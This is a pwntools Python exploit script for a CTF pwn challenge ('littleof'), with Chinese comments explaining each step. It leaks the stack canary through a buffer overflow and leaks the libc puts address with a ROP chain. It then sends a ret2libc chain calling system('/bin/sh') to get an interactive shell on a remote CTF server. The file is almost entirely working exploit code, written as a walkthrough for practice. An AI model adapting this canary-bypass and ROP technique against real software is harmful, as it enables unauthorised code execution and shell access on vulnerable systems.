from pwn import *
from LibcSearcher import *

context(os = 'linux', arch = 'amd64', log_level = 'debug')

p = remote('node4.anna.nssctf.cn', '25160')
path = r"E:\ctf\pwn\[2021 鹤城杯]littleof\littleof"
elf = ELF(path)
rop = ROP(path)

pop_rdi = 0x0400863
ret_ = 0x040059e
main_ = 0x04006E2
puts_got = elf.got['puts']
puts_plt = elf.plt['puts']

# canary 地址 在 canary 距离 buf 还有 8 字节， 我们需要 - 9才能得到 canary
# 用 'b' 替换 它的 \x00 使得停止在 -1
payload = flat(b'a' * (0x50 - 9), b'b')
p.sendline(payload)

p.recvuntil(b'ab\n')
# 接收anary地址，接收7个字符串不足八个用\x00补齐然后用u64进行打包（注意这里是rjust也就是右对齐字符串）
canary_ = u64(p.recv(7).rjust(8, b'\x00'))

print(hex(canary_))

# 拿到地址后我们编写payload， 来得到libc的puts值
payload2 = flat(b'a' * (0x50 - 8), p64(canary_), p64(0), p64(pop_rdi), p64(puts_got), p64(puts_plt), p64(main_))
p.sendline(payload2)
# 截断puts_libc
p.recvuntil(b'I hope you win') 
pust_libc = u64(p.recvuntil(b'\x7f')[-6:].ljust(8,b'\x00'))
print(hex(pust_libc))

# 查不到
# libc = LibcSearcher('puts', pust_libc)

libc_base = pust_libc - 0x80aa0
system_addrs = libc_base + 0x4f550
bin_sh_addrs = libc_base + 0x1b3e1a

# 重复第一个步骤这里再次获取canary地址是因为我们再上一次payload中最后一段写入了main函数所以程序再执行完上一次的paylaod后会重新运行程序这里就重头开始了，又因为程序是需要输入两次而我们又是再第二次输入时进行构造payload返回地址所以此处我们就要再获取一次canary地址
payload3 = b'a'*(0x50-9) + b'b'  # 这里0x50-9多减一个1是因为方便我们定位
p.sendlineafter(b'Do you know how to do buffer overflow?', payload3)
p.recvuntil(b'ab\n')
canary_addr2 = u64(p.recv(7).rjust(8,b'\x00'))
print(hex(canary_addr2))

# 构造shellcode
payload4 = b'a' * (0x50-8) + p64(canary_addr2) + p64(0) + p64(ret_) + p64(pop_rdi) + p64(bin_sh_addrs) + p64(system_addrs) # 构造第二次payload这里添加ret的地址是为了保证栈对齐。
p.sendlineafter(b'Try harder!', payload4)

p.interactive()